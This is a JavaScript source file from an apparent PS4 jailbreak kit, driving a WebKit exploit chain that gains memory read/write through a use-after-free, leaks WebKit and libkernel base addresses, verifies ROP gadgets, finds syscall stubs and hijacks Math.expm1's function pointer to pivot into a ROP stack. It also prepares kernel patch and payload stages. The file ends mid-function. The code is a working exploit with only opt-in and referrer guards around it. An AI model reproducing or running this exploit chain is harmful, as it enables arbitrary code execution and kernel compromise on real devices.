import { establishPrimitive } from "./core.js?v=1403";
import { installWindowP, pairStatus } from "./mem.js?v=1402";
import { int64 } from "./int64.js?v=1402";
import { offsetsFor, PS4 } from "./ps4_offsets.js?v=1404p1";
import * as afterglowModule from "./afterglow-g.js?v=1404p12";

const outEl = document.getElementById("out");
const stateEl = document.getElementById("state");
const lines = [];
let passCount = 0,
  failCount = 0;
let armedEver = false;
const params = new URLSearchParams(location.search);

/* The retry notice. Two things lead here: the chain throws, or it stalls
   without a word. The watchdog covers the second case. It cannot fire when
   the whole WebProcess is gone -- then the screen stays as it is -- but in
   the commoner case, a stuck thread on a live page, the notice appears. */
let lastMark = Date.now();
let retryShown = false;

function showNotice(text) {
  try {
    const box = document.createElement("div");
    box.className = "notice";
    box.textContent = text;
    (document.getElementById("out") || document.body).appendChild(box);
    document.body.classList.add("fail");
  } catch (e) {}
}

function showRetry() {
  if (retryShown) return;
  retryShown = true;
  showNotice("exploit failed - please retry (reopen browser)");
}

const WATCHDOG_MS = 45000;
const watchdog = setInterval(function () {
  if (Date.now() - lastMark > WATCHDOG_MS) {
    try { clearInterval(watchdog); } catch (e) {}
    showRetry();
  }
}, 5000);

/* The referrer guard. The console's browser restores the page it had open
   last. If that was the armed chain it would run again with nobody in front
   of the screen, so arming requires a step from this folder's landing page.
   The guard lives here rather than in the server, so it holds however the
   files are served. */
const FROM_LANDING = (function () {
  try {
    if (!document.referrer) return false;
    const r = new URL(document.referrer);
    if (r.origin !== location.origin) return false;
    const cameFrom = r.pathname.replace(/[^/]*$/, "");
    const here = location.pathname.replace(/[^/]*$/, "");
    if (cameFrom !== here) return false;
    const file = r.pathname.slice(cameFrom.length);
    return file === "" || file === "index.html" || file === "blackdiamond-clean-core-v1.html";
  } catch (e) {
    return false;
  }
})();

/* A page the browser restored must do nothing at all. Until this sat here,
   the refusal came only after the WebKit stage had already run in full --
   harmless to the kernel, but pointless work on a page nobody asked to run.
   Send it back to the start page instead; from there the ordinary route
   takes over, autostart included, and it arms with a proper referrer and a
   visible countdown. A probe is exempt: it fires nothing and patches
   nothing. */
const SENT_HOME = (function () {
  const want = params.get("afterglow");
  if (!want || want === "probe" || FROM_LANDING) return false;
  try {
    /* Pin the page to the .fail look: the message lives in #msg, which is
       hidden in log mode, and the URL decides whether log mode is on. */
    document.body.className = "fail";
    const msgEl = document.getElementById("msg");
    if (msgEl) {
      msgEl.textContent =
        "Restored by the browser. Nothing has been run -- " +
        "going back to the start page.";
    }
  } catch (e) {}
  /* replace(), not assign(): the refused page must not stay in the history,
     or stepping back lands straight on it again. */
  setTimeout(function () {
    try {
      location.replace("blackdiamond-clean-core-v1.html");
    } catch (e) {}
  }, 1500);
  return true;
})();

const PROBE_MODE = params.get("probe") === "1";
const STOP_BEFORE_DOUBLE = params.get("stop") === "beforedouble";

const VERBOSE = params.get("verbose") === "1";
const PROSE = [
  / -- /,
  /\.\s/,
  /;\s/,
  /,\s+(which|so|and that|because|since|as that)\s/,
  /\s+(because|rather than|instead of|so that|which is|which means|which the|so the)\s/,
  /\s+so\s+[a-z]/,
  /\s+\([a-z][^)]{40,}\)/,
];
function terse(s) {
  if (VERBOSE || s == null) return s;
  s = String(s);
  for (const re of PROSE) {
    const m = re.exec(s);
    if (m && m.index > 0) s = s.slice(0, m.index);
  }
  s = s.replace(/\s+$/, "");
  if (s.length > 140) s = s.slice(0, 140) + "...";
  return s;
}

const SHOW_LOG = params.get("log") === "1";

/* UPDATE_RAM_BOX */
const ramBox =
  document.getElementById("ramBox");

function formatMB(bytes) {
  bytes = Number(bytes || 0);

  if (bytes <= 0) {
    return "0MB";
  }

  return (
    (bytes / (1024 * 1024)).toFixed(2) +
    "MB"
  );
}

function updateRamBox() {
  if (!ramBox) {
    return;
  }

  let heapText =
    "JS heap: N/A";

  try {
    if (
      performance &&
      performance.memory
    ) {
      const used =
        Number(
          performance.memory.usedJSHeapSize || 0,
        );

      const limit =
        Number(
          performance.memory.jsHeapSizeLimit || 0,
        );

      if (limit > 0) {
        const percent =
          used / limit * 100;

        heapText =
          "JS heap: " +
          percent.toFixed(1) +
          "% (" +
          formatMB(used) +
          "/" +
          formatMB(limit) +
          ")";
      } else {
        heapText =
          "JS heap: " +
          formatMB(used);
      }
    }
  } catch (ramError) {
    heapText =
      "JS heap: error";
  }

  let coreText =
    "core: N/A";

  try {
    const info =
      globalThis.__CORE_MEM_INFO;

    if (info) {
      coreText =
        "core: slots=" +
        info.slots +
        " drain=" +
        info.drainCount +
        "x" +
        formatMB(info.drainSize) +
        " est=" +
        formatMB(info.estimatedBytes) +
        " mem=" +
        info.memLevel;
    }
  } catch (coreError) {
    coreText =
      "core: error";
  }

  ramBox.textContent =
    heapText + " | " + coreText;
}

if (ramBox) {
  updateRamBox();

  setInterval(
    updateRamBox,
    500,
  );
}

/* Not when the page is on its way home: log mode hides #msg, which is
   where that notice sits. */
if (SHOW_LOG && !SENT_HOME && document.body) document.body.className = "log";
function finishUI(ok) {
  if (SHOW_LOG || !document.body) return;
  const m = document.getElementById("msg");
  if (m)
    m.textContent = ok
      ? "DONE"
      : armedEver
        ? "Restart your console"
        : "Refresh the page and run again";
  document.body.className = ok ? "done" : "fail";
}
function mark(tag, detail) {
  lastMark = Date.now();
  const raw = detail;
  detail = terse(detail);

  lines.push(
    tag +
    (
      detail == null || detail === ""
        ? ""
        : "  " + detail
    ),
  );

  if (lines.length > 600) {
    lines.splice(
      0,
      lines.length - 600,
    );
  }

  // Persist genuine runtime marks for inspection after a successful return.
  // Never claim that a missing log means success: a crashed WebProcess may
  // never flush its last entries.
  // Avoid repeated synchronous localStorage writes during the hot probe.
  // A crash can still lose the last unflushed marks.
  try {
    const now = Date.now();
    if (!mark.lastPersist || now - mark.lastPersist >= 1500 || /(?:ERROR|FAIL|AG-PROBE-RETURN|AG-HANDOFF|AG-PROBE-START|FW1404-PROBE-ROUTE)/.test(tag)) {
      localStorage.setItem("bd1404.online.lastlog", lines.join("\n"));
      localStorage.setItem("bd1404.online.lasttime", new Date().toISOString());
      mark.lastPersist = now;
    }
  } catch (storageError) {}

  if (SHOW_LOG && outEl) {
    outEl.textContent =
      lines.join("\n");

    outEl.scrollTop =
      outEl.scrollHeight;
  }

}

function trace(tag, detail) {
  if (VERBOSE) mark(tag, detail);
}
function state(t, c) {
  if (!SHOW_LOG || !stateEl) return;
  stateEl.textContent = t;
  stateEl.className = c || "";
}
function check(name, ok, detail) {
  if (ok) {
    passCount++;
    mark("PROOF-OK", name + (detail ? "  " + detail : ""));
  } else {
    failCount++;
    mark("PROOF-FAIL", name + (detail ? "  " + detail : ""));
  }
  return ok;
}

const SYS = {
  getpid: 20,
  getuid: 0x18,
  close: 6,
  socket: 97,
  socketpair: 0x87,
  getsockopt: 118,
  setsockopt: 0x69,
  mmap: 477,
  munmap: 73,
  thr_self: 432,
  getgroups: 79,
  getgid: 47,
  cpuset_getaffinity: 487,
  cpuset_setaffinity: 488,
  aio_multi_poll: 664,
  aio_multi_delete: 662,
  getegid: 43,
  aio_multi_wait: 663,
  aio_multi_cancel: 666,
  aio_submit_cmd: 669,
  write: 4,
  sysctl: 202,
  kill: 37,
  getppid: 39,
};
const JSVALUE_UNDEFINED = new int64(0x0a, 0xfffffff7);
const keepAlive = [];
let mainMf = null,
  mainOrig = null,
  mainArmed = false;
let pinRestore = null;

let jbRestoreHook = null;
let allDone = false,
  jailbroken = false,
  kpatched = false,
  payloadRunning = false;

(async function () {
  if (SENT_HOME) return;
  let p = null;

  const opened = [];
  let closeFd = null;
  try {
    const { key, off } = offsetsFor(navigator.userAgent);
    mark("BUILD", "jb=skipjb2 base=ef1670a");
    mark("FW", key || "(not a PS4 UA)");
    if (!off) {
      /* NONPS4-DEBUG */
      try {
        document.body.classList.add("log");
      } catch (e) {}

      state("not a PS4 browser - debug mode", "warn");

      mark(
        "NONPS4-DEBUG",
        "ua=" + (navigator.userAgent || "unknown"),
      );

      try {
        mark(
          "NONPS4-OFFSETS",
          "supported=" + Object.keys(PS4).join(","),
        );
      } catch (e) {
        mark("NONPS4-OFFSETS", "error=" + String(e));
      }

      try {
        const off14 = PS4["14.00"];

        if (off14) {
          mark(
            "NONPS4-14",
            "present " +
            "webkit=" + off14.wk_expm1_builtin +
            " poprdi=0x" + off14.wk_POP_RDI_RET.toString(16) +
            " poprsi=0x" + off14.wk_POP_RSI_RET.toString(16) +
            " poprdx=0x" + off14.wk_POP_RDX_RET.toString(16),
          );
        } else {
          mark("NONPS4-14", "entry=missing");
        }
      } catch (e) {
        mark("NONPS4-14", "error=" + String(e));
      }

      try {
        const info = globalThis.__CORE_MEM_INFO;

        if (info) {
          mark(
            "NONPS4-CORE",
            "hx1400=" + info.hx1400 +
            " memLevel=" + info.memLevel +
            " slots=" + info.slots +
            " drain=" + info.drainCount +
            " est=" + info.estimatedBytes,
          );
        } else {
          mark("NONPS4-CORE", "info=missing");
        }
      } catch (e) {
        mark("NONPS4-CORE", "error=" + String(e));
      }

      allDone = true;
      return;
    }
    const fwKey = key || "unknown";

    // How many tries the WebKit stage gets. An attempt costs nothing in the
    // kernel -- this stage is a userland UAF in JavaScript, and a miss is
    // simply repeated. About one in three lands, so a low ceiling gives up on
    // a page that would have worked; this one puts that failure well under a
    // tenth of a percent.
    // V11: the upstream p39 diagnostic probe must not trigger the core.js
    // internal AUTO-RETRY-SCHEDULED loop. One attempt per page open.
    // Other routes (including TEST A) retain their previous attempt policy.
    const P39_BOUNDED = params.get("afterglow") === "probe" && params.get("p39") === "1";
    // Two internal attempts at most, never automatic page reload. Core itself
    // determines whether a retry is safe; this is only an upper bound.
    const ATTEMPTS = P39_BOUNDED ? 2 : Math.max(1, parseInt(params.get("attempts") || "8", 10) || 8);

    const PRIMITIVE_ONLY = params.get("stop") === "primitive";

    if (PRIMITIVE_ONLY) {
      state("testing WebKit primitive...", "warn");

      await new Promise(function (resolve) {
        setTimeout(resolve, 0);
      });

      const PRIMITIVE_LOUD = /FAIL|ERROR|THREW|RETRY|ABORT|PASS/i;

      const carrier = await establishPrimitive({
        maxAttempts: ATTEMPTS,
        onEvent: function (tag, detail, attempt) {
          const writer = PRIMITIVE_LOUD.test(tag) ? mark : trace;

          writer(
            tag,
            (attempt != null ? "[" + attempt + "] " : "") +
              (detail || ""),
          );
        },
      });

      installWindowP(carrier, { promote: false });

      const pp = window.p;

      const cell = pp.leakval(Math.expm1);

      const nativeFn = pp.read8(
        pp.read8(cell.add32(0x18)).add32(
          off.wk_JSFunction_m_function,
        ),
      );

      const webkitBase = nativeFn.sub32(
        off.wk_expm1_builtin,
      );

      const aligned = function (value) {
        return value.hi > 0 && (value.low & 0x3fff) === 0;
      };

      const primitiveOk = aligned(webkitBase);

      try {
        const errorFn = pp.read8(
          webkitBase.add32(off.wk___imp___error),
        );

        const libkernelBase = errorFn.sub32(
          off.k__error,
        );

        mark(
          "BASES",
          "webkit=" + webkitBase +
          " libkernel=" + libkernelBase,
        );
      } catch (baseError) {
        mark(
          "BASES",
          "webkit=" + webkitBase +
          " libkernel=unresolved",
        );
      }

      mark(
        "PRIMITIVE-ONLY",
        primitiveOk
          ? "BASE-ALIGN-ONLY (independent verifier follows)"
          : "FAIL (module base alignment)",
      );
      // Independent, reversible verification on a fresh userland-owned buffer.
      // No kernel address, syscall, ROP, or firmware patch is involved.
      // This verifies the actual installed p.read1/p.write1 primitives, not
      // merely that a function exists or a module base is aligned.
      let rwVerified = false;
      try {
        const owned = new ArrayBuffer(64);
        const bytes = new Uint8Array(owned);
        for (let i = 0; i < bytes.length; i++) bytes[i] = (i * 37 + 19) & 255;
        const obj = pp.leakval(owned);
        const impl = pp.read8(obj.add32(off.wk_ArrayBuffer_m_impl));
        const backing = pp.read8(impl.add32(off.wk_ArrayBuffer_m_contents_m_data));
        const target = backing.add32(23);
        const original = bytes[23];
        const readBefore = pp.read1(target);
        if (readBefore !== original) throw new Error("read mismatch: JS=" + original + " p=" + readBefore);
        mark("WEBKIT-READ-VERIFIED", "owned ArrayBuffer byte matched independently; kernel R/W NOT implied");
        const changed = original ^ 0x5a;
        let attemptedWrite = false;
        let restoreOk = false;
        try {
          attemptedWrite = true;
          pp.write1(target, changed);
          const jsObserved = bytes[23];
          const pObserved = pp.read1(target);
          if (jsObserved !== changed || pObserved !== changed) {
            throw new Error("write mismatch: JS=" + jsObserved + " p=" + pObserved);
          }
          rwVerified = true;
          mark("WEBKIT-RW-VERIFIED", "reversible byte write observed by independent JS view and p.read1; userland only");
        } finally {
          // Always restore the original byte even if verification fails.
          if (attemptedWrite) {
            try { pp.write1(target, original); } catch (restoreErr) {
              mark("WEBKIT-RESTORE-ERROR", String(restoreErr));
            }
          }
          if (bytes[23] !== original) {
            bytes[23] = original;
            rwVerified = false;
            mark("WEBKIT-RESTORE-FALLBACK", "primitive restore failed; JS fallback used; result UNVERIFIED");
          }
        }
        if (bytes[23] !== original || pp.read1(target) !== original) {
          rwVerified = false;
          throw new Error("buffer restore verification failed");
        }
      } catch (verifyError) {
        mark("WEBKIT-RW-UNVERIFIED", String(verifyError));
      }
      mark("WEBKIT-RW-RESULT", rwVerified ? "USERLAND_RW_VERIFIED" : "UNVERIFIED");
      // Additional independent allocations. Every byte is restored, even on failure.
      // These are userland-owned buffers, NOT arbitrary kernel addresses.
      let checked = 0;
      let multiOk = true;
      let multiRestoreFailures = 0;
      const allocations = [new ArrayBuffer(96), new ArrayBuffer(160), new ArrayBuffer(256)];
      for (let b = 0; b < allocations.length; b++) {
        const view = new Uint8Array(allocations[b]);
        for (let j = 0; j < view.length; j++) view[j] = (j * 29 + b * 53 + 7) & 255;
        try {
          const objectAddr = pp.leakval(allocations[b]);
          const implAddr = pp.read8(objectAddr.add32(off.wk_ArrayBuffer_m_impl));
          const dataAddr = pp.read8(implAddr.add32(off.wk_ArrayBuffer_m_contents_m_data));
          const positions = [3, 37, view.length - 5];
          for (const pos of positions) {
            const addr = dataAddr.add32(pos);
            const before = view[pos];
            if (pp.read1(addr) !== before) throw new Error("read mismatch buffer=" + b + " offset=" + pos);
            const changed = before ^ 0xa5;
            try {
              pp.write1(addr, changed);
              if (view[pos] !== changed || pp.read1(addr) !== changed) {
                throw new Error("write mismatch buffer=" + b + " offset=" + pos);
              }
            } finally {
              try { pp.write1(addr, before); }
              catch (restoreError) {
                multiRestoreFailures++;
                multiOk = false;
                mark("MULTI-RESTORE-ERROR", String(restoreError));
              }
              if (view[pos] !== before) {
                multiRestoreFailures++;
                multiOk = false;
                view[pos] = before;
                mark("MULTI-RESTORE-FALLBACK", "buffer=" + b + " offset=" + pos + " primitive restore unverified");
              }
            }
            if (view[pos] !== before || pp.read1(addr) !== before) {
              throw new Error("restore mismatch buffer=" + b + " offset=" + pos);
            }
            checked++;
          }
        } catch (multiError) {
          multiOk = false;
          mark("WEBKIT-MULTI-FAIL", "buffer=" + b + " " + String(multiError));
          break;
        }
      }
      mark("WEBKIT-MULTI-RESULT", (multiOk && multiRestoreFailures === 0 && checked === 9 && rwVerified)
        ? "OWNED_MULTIBUFFER_RW_VERIFIED checks=9 buffers=3 (arbitrary R/W NOT proven)"
        : "UNVERIFIED checks=" + checked + " buffers=3");


      allDone = true;
      finishUI(false); // Do not display success for alignment-only evidence.
      return;
    }


    // Firmware 14.04: no verified kernel R/W vector.
    // Full-chain execution is a deliberate opt-in, never an automatic launch.
    // The ?stop=primitive research path above remains available separately.
    if (fwKey === "14.04") {
      // A diagnostic probe is not the full kernel chain. Only the exact
      // afterglow=probe route bypasses the explicit full-chain opt-in.
      // Unknown afterglow values and normal full-chain requests stay gated.
      const afterglowProbeOnly = params.get("afterglow") === "probe";
      if (afterglowProbeOnly) {
        mark("FW1404-PROBE-ROUTE", "Afterglow probe requested; full-chain opt-in not required; kernel R/W NOT VERIFIED");
      }
      if (!afterglowProbeOnly && params.get("unsafe_full") !== "1") {
        mark("FW1404-EXPLICIT-OPT-IN-REQUIRED",
          "full chain is experimental; add unsafe_full=1 only if you accept crash/reboot risk");
        state("14.04 experimental full chain requires explicit opt-in", "warn");
        allDone = true;
        finishUI(false);
        return;
      }
      if (!afterglowProbeOnly) {
        mark("FW1404-EXPERIMENTAL-UNBLOCKED",
          "explicit user opt-in; kernel R/W NOT VERIFIED; crash/reboot possible");
      }
    }

    const DO_JB = params.get("jb") !== "0";
    const DO_PATCH = params.get("patch") !== "0";
    const DO_PAYLOAD = params.get("payload") !== "0";
    const SKIPJB = params.get("skipjb") !== "0";

    const KEEP_JB = params.get("keepjb") === "1";

    // afterglow brings its own kernel stage, so this run does not need the
    // host's kernel table at all.
    const OWN_KERNEL_STAGE = !!params.get("afterglow");
    const NEED_K = OWN_KERNEL_STAGE ? [] : [
      "k_idt_rsvd",
      "k_oid_kern_file",
      "k_oid_maxfilesperproc",
      "k_oid_maxprocperuid",
      "k_oid_maxfiles",
      "k_arg1_maxfilesperproc",
      "k_arg1_maxprocperuid",
      "k_arg1_maxfiles",
      "k_prison0",
      "k_rootvnode",
    ];
    const missing = NEED_K.filter((k) => off[k] === undefined);
    if (
      !check(
        "kernel-table-present",
        missing.length === 0 || PROBE_MODE,
        "fw=" +
          fwKey +
          " missing=[" +
          missing.join(",") +
          "]" +
          " -- dump this firmware with kdump5.html and derive its table" +
          " with tools/kderive.py; stage=pre_primitive",
      )
    )
      return;

    // With its own kernel stage, afterglow carries its own patch set
    // (patchset.bin) and picks the payload from ?mode. The host's names for
    // these never applied here.
    const KPATCH_FILE = OWN_KERNEL_STAGE
      ? "patchset.bin (afterglow)"
      : "patches/" + (off.kpatch || fwKey.replace(".", "") + ".bin");
    const PAYLOAD_FILE = OWN_KERNEL_STAGE
      ? "hen.bin|goldhen.bin (per ?mode)"
      : off.payload || "payload.bin";
    const needPatch = OWN_KERNEL_STAGE ? [] : ["k_sysent_661", "k_jmp_rsi"].filter(
      (k) => off[k] === undefined,
    );
    if (
      !check(
        "kpatch-table-present",
        !DO_PATCH || PROBE_MODE || needPatch.length === 0,
        "missing=[" +
          needPatch.join(",") +
          "] blob=" +
          KPATCH_FILE +
          " -- build it from patches/<fw>.c, see patches/1300.c",
      )
    )
      return;
    const needPl = OWN_KERNEL_STAGE ? [] : ["wk___imp_pthread_create", "k_pthread_create"].filter(
      (k) => off[k] === undefined,
    );
    if (
      !check(
        "payload-table-present",
        !DO_PAYLOAD || PROBE_MODE || needPl.length === 0,
        "missing=[" + needPl.join(",") + "] payload=" + PAYLOAD_FILE,
      )
    )
      return;
    mark("FW-STATUS", off.fw_status || "none");
    mark(
      "FW-KTABLE",
      "idt_rsvd=" +
        (
          off.k_idt_rsvd === undefined
            ? "undefined"
            : "0x" + off.k_idt_rsvd.toString(16)
        ) +
      " prison0=" +
        (
          off.k_prison0 === undefined
            ? "undefined"
            : "0x" + off.k_prison0.toString(16)
        ) +
      " rootvnode=" +
        (
          off.k_rootvnode === undefined
            ? "undefined"
            : "0x" + off.k_rootvnode.toString(16)
        ) +
      " kpatch=" +
        KPATCH_FILE +
      " payload=" +
        PAYLOAD_FILE +
      " src=ps4_offsets.js",
    );

    // ---- benign-miss auto-retry (reads only, before any kernel write) ----
    // A passA/passB "no crossing" is a recoverable reclaim miss in the READ
    // phase -- no kernel .data/.text has been touched yet, so reloading and
    // retrying is safe. The counter lives in sessionStorage so it survives
    // the reload and is cleared the moment the read phase succeeds, so a
    // later manual run always starts fresh. NEVER call retryBenign() after a
    // kernel write: a reload would re-enter with the kernel already modified.
    // A hard KP (a total reclaim miss that faults inside the cancel walk)
    // cannot be caught here and still needs a reboot -- this only recovers
    // the benign, detectable misses.
    const retryArg = parseInt(params.get("retry") || "", 10);
    // Probe on 14.04: no automatic page reload after a failed attempt.
    // Other routes retain their prior default, capped at four.
    const isP39Probe = params.get("afterglow") === "probe" && params.get("p39") === "1";
    const RETRY_MAX = isP39Probe ? 0 :
      (Number.isFinite(retryArg) && retryArg >= 0 ? Math.min(retryArg, 4) : 4);
    const RETRY_KEY = "jb1352-read-retry";
    const retryCount = () => {
      try {
        const v = parseInt(sessionStorage.getItem(RETRY_KEY) || "0", 10);
        return Number.isFinite(v) && v > 0 ? v : 0;
      } catch (e) {
        return 0;
      }
    };
    const clearRetry = () => {
      try {
        sessionStorage.removeItem(RETRY_KEY);
      } catch (e) {}
    };
    const retryBenign = (why) => {
      if (isP39Probe) {
        mark("P39-AUTO-RETRY-DISABLED", "reason=" + why + "; manual review required");
        clearRetry();
        return false;
      }
      const n = retryCount();
      if (n >= RETRY_MAX) {
        mark(
          "AUTO-RELOAD-GIVEUP",
          "why=" + why + " reloads=" + n + " -- reboot and try again",
        );
        return false;
      }
      let stored = -1;
      try {
        sessionStorage.setItem(RETRY_KEY, String(n + 1));
        stored = parseInt(sessionStorage.getItem(RETRY_KEY) || "-1", 10);
      } catch (e) {
        stored = -1;
      }
      if (stored !== n + 1) {
        mark(
          "AUTO-RELOAD-NO-STORAGE",
          "why=" + why + " wrote=" + (n + 1) + " read=" + stored,
        );
        return false;
      }
      mark("AUTO-RELOAD", "why=" + why + " reload=" + (n + 1) + "/" + RETRY_MAX);
      setTimeout(() => {
        try {
          location.reload();
        } catch (e) {}
      }, 400);
      return true;
    };
    if (isP39Probe) {
      clearRetry();
      mark("P39-STABILITY-GUARD", "auto-reload disabled; at most two internal attempts per page open");
    } else if (retryCount() > 0) {
      mark("AUTO-RELOAD-RESUME", "reload=" + retryCount() + "/" + RETRY_MAX);
    }

    if (P39_BOUNDED) {
      mark("P39-CORE-ATTEMPT-LIMIT", "maxAttempts=2; no automatic page reload; safe retries only");
    }
    state("running the primitive...", "warn");
    await new Promise((r) => setTimeout(r, 0));

    const PRIMITIVE_LOUD = /FAIL|ERROR|THREW|RETRY|ABORT|PASS/i;
    const carrier = await establishPrimitive({
      maxAttempts: ATTEMPTS,
      onEvent: (t, d, a) =>
        (PRIMITIVE_LOUD.test(t) ? mark : trace)(
          t,
          (a != null ? "[" + a + "] " : "") + (d || ""),
        ),
    });
    installWindowP(carrier, { promote: false });
    if (!window.p) throw new Error("window.p was not installed");
    p = window.p;
    mark(
      "PAIR-STATUS",
      "state=" +
        pairStatus.state +
        " promoted=" +
        pairStatus.promoted +
        "   (promotion off: the 137 MB stays pinned)",
    );
    mark("PRIMITIVE-CARRIER-INSTALLED", "memory read/write NOT independently verified");

    const cell = p.leakval(Math.expm1);
    const nativeFn = p.read8(
      p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function),
    );
    const webkitBase = nativeFn.sub32(off.wk_expm1_builtin);
    const errorFn = p.read8(webkitBase.add32(off.wk___imp___error));
    let libkernelBase = errorFn.sub32(off.k__error);

    if (OWN_KERNEL_STAGE || PROBE_MODE) {
      const libkernelAdjust =
        libkernelBase.low & 0x3fff;

      if (libkernelAdjust !== 0) {
        libkernelBase =
          libkernelBase.sub32(
            libkernelAdjust,
          );

        mark(
          "HX1400-LIBKERNEL-ALIGN",
          "adjust=0x" +
          libkernelAdjust.toString(16) +
          " base=" +
          libkernelBase,
        );
      }
    }

    mark("BASES", "webkit=" + webkitBase + " libkernel=" + libkernelBase);
    const aligned = (v) => v.hi > 0 && (v.low & 0x3fff) === 0;
    if (
      !check(
        "module-bases-0x4000-aligned",
        aligned(webkitBase) && aligned(libkernelBase),
        "",
      )
    )
      return;

    mark("MODULE-BASE-ALIGN-OK", "alignment check only; arbitrary R/W NOT verified");

    const G = {};
    const GAD = [
      ["POP_RDI_RET", off.wk_POP_RDI_RET, [0x5f, 0xc3]],
      ["POP_RSI_RET", off.wk_POP_RSI_RET, [0x5e, 0xc3]],
      ["POP_RDX_RET", off.wk_POP_RDX_RET, [0x5a, 0xc3]],
      ["POP_RCX_RET", off.wk_POP_RCX_RET, [0x59, 0xc3]],
      ["POP_R8_RET", off.wk_POP_R8_RET, [null, 0x58, 0xc3]],
      ["POP_R9_RET", off.wk_POP_R9_RET, [null, 0x59, 0xc3]],
      ["POP_RAX_RET", off.wk_POP_RAX_RET, [0x58, 0xc3]],
      ["LEAVE_RET", off.wk_LEAVE_RET, [0xc9, 0xc3]],
      [
        "MOV_RDI_RAX_RET",
        off.wk_MOV_QWORD_PTR_RDI_RAX_RET,
        [0x48, 0x89, 0x07, 0xc3],
      ],
      ["G0", off.wk_MOV_RDI_RSI_30_CALL, [0x48, 0x8b, 0x7e, 0x30]],
      ["G1", off.wk_POP_RAX_MOV_RAX_JMP_18, [0x58, 0x48, 0x8b, 0x07]],
      ["G2", off.wk_PUSH_RBP_MOV_RBP_RSP_10, [0x55, 0x48, 0x89, 0xe5]],
      ["G3", off.wk_MOV_RDI_RAX_8_CALL_20, [0x48, 0x8b, 0x78, 0x08]],
      [
        "G4",
        off.wk_MOV_RDX_RAX_18_CALL_10,
        [0x48, 0x8b, 0x50, off.pivot_view_sp],
      ],
      ["G5", off.wk_PUSH_RDX_POP_RSP_RET, [0x52, 0x5c, 0xc3]],
    ];
    let gated = 0;
    for (const [nm, rva, pat] of GAD) {
      const a = webkitBase.add32(rva);
      let good = true;
      for (let i = 0; i < pat.length; ++i) {
        if (pat[i] === null) continue;
        if (p.read1(a.add32(i)) !== pat[i]) {
          good = false;
          break;
        }
      }
      if (good) {
        G[nm] = a;
        gated++;
      } else mark("GADGET-BAD", nm);
    }
    if (
      !check(
        "gadget-table-fits-module",
        gated === GAD.length,
        gated + "/" + GAD.length,
      )
    )
      return;
    const argGadget = [
      G.POP_RDI_RET,
      G.POP_RSI_RET,
      G.POP_RDX_RET,
      G.POP_RCX_RET,
      G.POP_R8_RET,
      G.POP_R9_RET,
    ];

    const stubAddr = new Map();
    let seeded = 0;
    if (off.k_stubs) {
      for (const numStr in off.k_stubs) {
        const num = +numStr,
          o = off.k_stubs[numStr];
        const v = p.read8(libkernelBase.add32(o));
        if ((v.low & 0x00ffffff) !== 0xc0c748 || v.hi >>> 24 !== 0x49) continue;
        if (((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0 !== num)
          continue;
        stubAddr.set(num, libkernelBase.add32(o));
        seeded++;
      }
    }
    const need = new Set(
      Object.keys(SYS)
        .map((k) => SYS[k])
        .filter((n) => !stubAddr.has(n)),
    );
    let scanned = 0;
    for (let o = 0; o < off.k_scan_stage1 && need.size; o += 16) {
      const v = p.read8(libkernelBase.add32(o));
      if ((v.low & 0x00ffffff) !== 0xc0c748 || v.hi >>> 24 !== 0x49) continue;
      const num = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
      if (!need.has(num)) continue;
      stubAddr.set(num, libkernelBase.add32(o));
      need.delete(num);
      scanned++;
    }
    mark("STUBS", "seeded=" + seeded + " scanned=" + scanned);
    const miss = Object.keys(SYS).filter((k) => !stubAddr.has(SYS[k]));
    if (!check("syscall-page-needs-stub", miss.length === 0, miss.join(",")))
      return;

    function bufAddr(ab) {
      const c = p.leakval(ab);
      return p.read8(
        p
          .read8(c.add32(off.wk_ArrayBuffer_m_impl))
          .add32(off.wk_ArrayBuffer_m_contents_m_data),
      );
    }
    function put(dv, at, v) {
      if (typeof v === "number") {
        dv.setUint32(at, v >>> 0, true);
        dv.setUint32(at + 4, v < 0 ? 0xffffffff : 0, true);
      } else {
        dv.setUint32(at, v.low >>> 0, true);
        dv.setUint32(at + 4, v.hi >>> 0, true);
      }
    }
    const PB_SIZE = Math.max(0x28, (off.pivot_view_sp + 8 + 0xf) & ~0xf);
    function makeCtx() {
      const sb = new ArrayBuffer(0x20),
        pb = new ArrayBuffer(PB_SIZE);
      const kb = new ArrayBuffer(0x2000),
        fb = new ArrayBuffer(0x40);
      keepAlive.push(sb, pb, kb, fb);
      const c = {
        storeDv: new DataView(sb),
        pivotDv: new DataView(pb),
        stackDv: new DataView(kb),
        frameDv: new DataView(fb),
        stackU8: new Uint8Array(kb),
        frameU8: new Uint8Array(fb),
      };
      keepAlive.push(
        c.storeDv,
        c.pivotDv,
        c.stackDv,
        c.frameDv,
        c.stackU8,
        c.frameU8,
      );
      c.S = bufAddr(sb);
      c.P = bufAddr(pb);
      c.K = bufAddr(kb);
      c.F = bufAddr(fb);
      put(c.storeDv, 0x00, G.G1);
      put(c.storeDv, 0x08, c.P);
      put(c.storeDv, 0x10, G.G3);
      put(c.storeDv, 0x18, G.G2);
      put(c.pivotDv, 0x00, c.P);
      put(c.pivotDv, 0x10, G.G5);
      put(c.pivotDv, 0x20, G.G4);
      return c;
    }
    function layout(c, target, args) {
      c.stackU8.fill(0);
      c.frameU8.fill(0);
      const insts = [];
      for (let i = 0; i < args.length; ++i) {
        insts.push(argGadget[i]);
        insts.push(args[i]);
      }
      const targetIdx = insts.length;
      insts.push(target);
      insts.push(G.POP_RDI_RET);
      insts.push(c.F);
      insts.push(G.MOV_RDI_RAX_RET);
      insts.push(G.POP_RAX_RET);
      insts.push(JSVALUE_UNDEFINED);
      insts.push(G.LEAVE_RET);
      let at = 0x2000 - 8 * insts.length;
      if (((c.K.low + at + 8 * targetIdx) & 0xf) !== 0) at -= 8;
      for (let i = 0; i < insts.length; ++i)
        put(c.stackDv, at + 8 * i, insts[i]);
      put(c.pivotDv, off.pivot_view_sp, c.K.add32(at));
    }
    const M = makeCtx();
    mainMf = p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function);
    mainOrig = p.read8(mainMf);
    const pivotObj = {};
    keepAlive.push(pivotObj);
    const pivotCell = p.leakval(pivotObj);
    p.write8(mainMf, G.G0);
    mainArmed = true;
    function callAddr(target, args) {
      layout(M, target, args);
      const saved = p.read8(pivotCell);
      p.write8(pivotCell, M.S);
      Math.expm1(pivotObj);
      p.write8(pivotCell, saved);
      return {
        lo: M.frameDv.getUint32(0, true),
        hi: M.frameDv.getUint32(4, true),
        i32: M.frameDv.getUint32(0, true) | 0,
      };
    }
